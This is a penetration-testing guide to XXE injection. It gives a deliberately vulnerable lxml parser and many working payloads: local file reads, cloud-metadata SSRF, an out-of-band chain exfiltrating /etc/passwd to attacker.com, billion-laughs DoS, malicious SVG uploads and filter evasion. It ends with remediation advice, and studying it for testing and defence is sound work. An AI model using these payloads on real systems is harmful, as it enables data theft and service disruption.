# 💣 XXE (XML External Entity) Injection

XXE occurs when an application **parses XML input** using a parser that is configured to resolve **external entities**, allowing an attacker to read local files, perform SSRF, or in some cases achieve denial of service / RCE.

XML parsers that process a `DOCTYPE` declaration with external entity references will fetch and embed that external content into the parsed document, which the attacker can then control.

## 🧠 1. What is XXE?

Many applications parse XML via libraries/functions like:

- `libxml2` / `lxml` (Python)
- `DocumentBuilderFactory` / `SAXParser` (Java)
- `XmlDocument` / `XDocument` (.NET)
- `simplexml_load_string()` / `DOMDocument` (PHP)
- `REXML` / `Nokogiri` (Ruby)

If the parser has **DTD processing and external entity resolution enabled** (often the default in older library versions), and user-supplied XML is parsed, an attacker can declare a `DOCTYPE` with an external entity that the parser will resolve on its behalf.

## 📥 2. Vulnerable Code Example & Mechanics

### Python Example (lxml)

```python
from lxml import etree

def parse_xml(xml_data):
    # No restriction on resolving entities
    parser = etree.XMLParser(resolve_entities=True)
    tree = etree.fromstring(xml_data, parser)
    return tree
```

If the input provided is:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<foo>&xxe;</foo>
```

The parser resolves `&xxe;` and embeds the contents of `/etc/passwd` into the parsed `<foo>` element, which is then reflected wherever that element's value is used.

## ⚡ 3. Entity Types & Declaration Patterns

The way the malicious entity is declared depends on the attack goal and whether the parser resolves parameter entities.

- **General (Internal) Entity** — `<!ENTITY name "value">` : Simple text substitution, no external interaction.
- **External General Entity** — `<!ENTITY name SYSTEM "URI">` : Fetches content from a file path or URL and substitutes it inline — the classic file-read/SSRF primitive.
- **Parameter Entity** — `<!ENTITY % name SYSTEM "URI">` : Only usable **inside the DTD itself** (referenced as `%name;`), used for blind/OOB exfiltration and bypassing filters that strip `&entity;` usage in the document body.
- **Nested/Chained Entities** — combining parameter entities to build a payload dynamically at parse time (used in OOB exfil chains).
- **`PUBLIC` vs `SYSTEM` identifiers** — `SYSTEM "URI"` fetches directly; `PUBLIC "id" "URI"` is a legacy form some parsers still resolve the same way.

## ⚠️ 3.1 Parameter Entity Restriction — Internal Subset vs External DTD

A parameter entity **cannot be referenced (`%name;`) inside the value of a general entity declaration if both are declared in the document's internal DTD subset** — most parsers reject this as malformed:

```xml
<!-- ❌ Error: parameter entity referenced inside internal subset -->
<!DOCTYPE document [
  <!ENTITY % sample "hello world">
  <!ENTITY wrapped "<body>%sample;</body>">
]>
<document>&wrapped;</document>
```

The standard workaround is to move the general entity declaration (the one that references the parameter entity) into an **externally-hosted DTD**, then pull that DTD in with its own parameter entity:

```xml
<!-- external.dtd, hosted on attacker server -->
<!ENTITY wrapped "<body>%sample;</body>">
```

```xml
<!-- victim payload -->
<!DOCTYPE document [
  <!ENTITY % sample "hello world">
  <!ENTITY % dtd SYSTEM "http://attacker.com/external.dtd">
  %dtd;
]>
<document>&wrapped;</document>
```

This is the same mechanism underlying the OOB exfiltration chain in §6.3/6.9 below — anytime a payload needs a parameter entity's value embedded inside another entity's declaration, that declaration has to live in an external DTD.

## 📍 4. Attack Surface & Discovery

### Common Entry Points

- **Explicit APIs:** Any endpoint that accepts `Content-Type: application/xml` or `text/xml`.
- **Hidden XML under other formats:**
  - **SOAP** web services (almost always XML under the hood).
  - **File uploads** that are actually XML-based: `.docx`, `.xlsx`, `.pptx` (OOXML/ZIP of XML), `.svg`, `.xml` config/import files, `GPX`/`KML` geodata files.
  - **SAML** authentication requests/responses (base64-encoded XML).
  - **RSS/Atom feed** parsers, import/export features ("import contacts from XML/OPML"), sitemap parsers.
- **Multipart/JSON endpoints that silently accept XML** — some frameworks auto-detect body type and parse XML even if the endpoint "looks" like a JSON API.

### Discovery Techniques

- **Content-Type Switching:** Change `Content-Type` to `application/xml` and send an XML-wrapped version of the normal JSON/form body — some backends still parse it.
- **File Upload Fuzzing:** Rename/repackage a malicious `.docx`/`.xlsx`/`.svg` and re-upload; unzip legitimate OOXML files to study which internal `.xml` parts get parsed.
- **Error Analysis:** Verbose parser stack traces (e.g., `libxml2`, `SAXParseException`) in responses confirm which library/version is in use.
- **Client-Side/API Spec Analysis:** WSDL files, Swagger/OpenAPI specs, or JS source referencing XML endpoints.

## 🧩 5. Context Fingerprinting

Before crafting payloads, determine how the XML is being consumed:

1. **Is the parsed value reflected?** Check whether any field from the XML (or a derived field) is echoed back in the response — this determines Direct vs Blind testing.
2. **DTD Processing Enabled?** Submit a harmless internal entity (`<!ENTITY test "hello"> ... &test;`) first — if it resolves, DTDs are processed at all.
3. **SYSTEM Entities Allowed?** Try a benign external reference (e.g., to your own listener) before attempting file reads.
4. **Parser & Platform:** Identify library via error messages/behavior (libxml2, Xerces, .NET XmlDocument, etc.) — this affects which protocol handlers (`file://`, `php://`, `jar:`, `expect://`) are supported.
5. **Network Egress:** Determine if the server can reach the internet at all (for OOB) or only internal ranges (useful for SSRF-via-XXE against internal services/cloud metadata).

## 🧪 6. Testing Methodologies

### 6.1 Non-Blind (In-Band) Testing — Local File Read

Reflected directly in the response:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<foo>&xxe;</foo>
```

```xml
<!-- Windows target -->
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini"> ]>
<foo>&xxe;</foo>
```

```xml
<!-- SSRF to internal service / cloud metadata -->
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
<foo>&xxe;</foo>
```

### 6.2 Blind — Error-Based Exfiltration

Forcing a parser error that leaks file contents inside the error message itself (useful when output isn't normally reflected):

```xml
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
```

If the parser throws a "file not found" style error, it often includes the attempted (now entity-substituted) path/content in the message.

### 6.3 Blind — Out-of-Band (OOB) Data Exfiltration via Parameter Entities

Used when there's no reflection and no error leakage — relies on the server making an outbound request to an attacker-controlled listener.

**Step 1 — Hosted malicious external DTD (`evil.dtd`) on attacker server:**

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfil;
```

**Step 2 — Victim payload referencing it:**

```xml
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
<foo>test</foo>
```

The server fetches `evil.dtd`, which then reads the local file and exfiltrates it as a GET parameter to the attacker's listener — confirmed via `interactsh`, `webhook.site`, or Burp Collaborator.

### 6.4 Blind — DNS-Based OOB Confirmation

Simplest "is XXE even reachable" check before building a full exfil chain:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://[unique-id].oast.site/xxe-test"> ]>
<foo>&xxe;</foo>
```

A hit on the OOB listener confirms external entity resolution is active, independent of file-read success.

### 6.5 XInclude Attack (when DOCTYPE itself is stripped/blocked)

Some applications only embed user XML as a **fragment** inside a larger document (so you can't control the `DOCTYPE`). XInclude can still achieve file disclosure:

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

### 6.6 Handling Illegal Characters in Exfiltrated Content (CDATA Wrapping)

Raw file content containing `&`, `<`, or `>` will break the XML parser mid-exfiltration (e.g. a config file containing `&` or a source file containing `<`). Wrapping the parameter entity's resolved value in a `CDATA` section prevents the parser from re-interpreting those characters:

```xml
<!-- external.dtd, hosted on attacker server -->
<!ENTITY % content SYSTEM "file:///etc/some-config-with-special-chars">
<!ENTITY wrapped "<![CDATA[ %content; ]]>">
```

```xml
<!-- victim payload -->
<!DOCTYPE root [
  <!ENTITY % dtd SYSTEM "http://attacker.com/external.dtd">
  %dtd;
]>
<root>&wrapped;</root>
```

If the `<![CDATA[` / `]]>` tokens themselves get stripped or mangled by an intermediate layer, the same wrapper can be built from numeric character references instead (`&#x3c;&#x21;&#x5b;&#x43;&#x44;&#x41;&#x54;&#x41;&#x5b;` for `<![CDATA[`, `&#x5d;&#x5d;&#x3e;` for `]]>`), which some parsers will still resolve correctly inside the entity value.

### 6.7 PHP Wrapper — `php://filter` for Base64-Safe Exfiltration

On PHP targets, `php://filter` is a more reliable alternative to CDATA wrapping: it base64-encodes the target file's content as it's read, which also sidesteps the special-character problem entirely (since base64 output only contains `[A-Za-z0-9+/=]`):

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [
  <!ENTITY test1 SYSTEM "php://filter/convert.base64-encode/resource=config.php">
]>
<root><value>&test1;</value></root>
```

`resource=` also accepts a full `file://` path (e.g. `resource=file:///app/config.php`) when the target isn't in the working directory. Decode the returned value with `base64 -d` to recover the original source.

### 6.8 Directory Listing via `file://`

Some parsers/platforms (commonly Java-based XML libraries) will return a **directory listing** instead of an error when `SYSTEM` points at a directory path rather than a file:

```xml
<!DOCTYPE rootnode [ <!ENTITY test1 SYSTEM "file:///etc/"> ]>
<note><from>&test1;</from></note>
```

Useful for enumerating a filesystem when exact file paths aren't known yet.

### 6.9 "Billion Laughs" / Entity Expansion DoS

Tests whether recursive internal entity expansion is restricted (no external interaction needed):

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!-- continue nesting lol4...lol9 -->
]>
<lolz>&lol9;</lolz>
```

### 6.10 File Upload Vector — Malicious OOXML/SVG

```xml
<!-- malicious .svg uploaded as an "image" -->
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg width="100" height="100" xmlns="http://www.w3.org/2000/svg">
  <text x="0" y="15">&xxe;</text>
</svg>
```

For `.docx`/`.xlsx`: unzip the file, inject the `DOCTYPE`/entity into `word/document.xml` or `xl/workbook.xml` (or `[Content_Types].xml`), then re-zip and upload.

## 🛡️ 7. Filter Evasion & Encoding Bypass

When basic `<!DOCTYPE` or `SYSTEM` strings are blacklisted:

- **Case Variation:** `<!DOCTYPE` vs `<!doctype` — some naive filters are case-sensitive.
- **UTF-7 / Alternate Encoding:** Encode the payload in UTF-7 if the app declares/accepts that charset, bypassing signature-based filters looking for raw ASCII `<!DOCTYPE`/`ENTITY`.
- **Parameter Entities Instead of General Entities:** Bypasses filters that strip `&xxe;`-style references from the document body but don't inspect the internal DTD subset.
- **External DTD Indirection:** Host the actual malicious declarations in an externally-referenced `.dtd` file (6.3 above) so the inline payload looks "clean" (just `%xxe;` with no visible `SYSTEM "file://..."`).
- **Protocol Handler Variation:** Depending on parser/platform, try alternate handlers: `php://filter/convert.base64-encode/resource=...` (PHP), `jar:http://...!/`, `netdoc://`, `expect://` (if `expect` module loaded).
- **Encoding the Target Path:** URL-encode or use `file:///` with double slashes/relative traversal if simple paths are blocked.

## ✅ 8. Confirmation & Classification Matrix

| Result Type | Description | Verification Criterion |
|---|---|---|
| **Direct (In-Band)** | File/URL content returned directly in response body | Reflected file contents (e.g., `root:x:0:0:root`) |
| **Error-Based (Semi-Blind)** | Content leaked inside a parser error/stack trace | Error message contains file path/content fragments |
| **Out-of-Band (OOB)** | Outbound request from server to attacker listener | HTTP/DNS interaction logged, optionally carrying exfiltrated data as a parameter |
| **DoS (Entity Expansion)** | Resource exhaustion from recursive entity expansion | Response hangs, times out, or server returns 500/crashes |

_Note: Always confirm DTD/entity support with a harmless internal entity first, before attempting file reads or OOB chains — this avoids false negatives caused by a parser that simply has DTDs disabled entirely._

## ⚒️ 9. Analysis Tools & Payload Repositories

- **Burp Suite:** Manual testing, Burp Collaborator for OOB detection, "Engagement tools > Generate XXE payload".
- **OWASP ZAP:** Automated XXE scan rules.
- **XXEinjector:** Automated tool for exploiting blind XXE with support for OOB and direct retrieval.
- **OOB Listeners:** `interactsh`, `webhook.site`, or custom DNS/HTTP listeners (same as command injection workflows).
- **Payload Resources:** [PayloadsAllTheThings - XXE Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)

## 🛡️ 10. Prevention & Remediation

- ❌ **Disable DTDs Entirely:** The most effective fix — most applications don't need DTD support at all (e.g., in Java: `factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`).
- ✅ **Disable External Entity Resolution:** If DTDs must be allowed, disable external general/parameter entities and XInclude specifically.
- ✅ **Use Safe-by-Default Parsers/Configs:** Prefer libraries/versions where external entity resolution is off by default (e.g., modern `lxml`/`defusedxml` in Python).
- ✅ **Least Privilege & Network Egress Control:** Restrict the parsing process's filesystem access and outbound network access to limit blast radius even if a bypass is found.
- ✅ **Use Data Formats Without Entities (where possible):** Prefer JSON over XML for new APIs when XML-specific features aren't required.

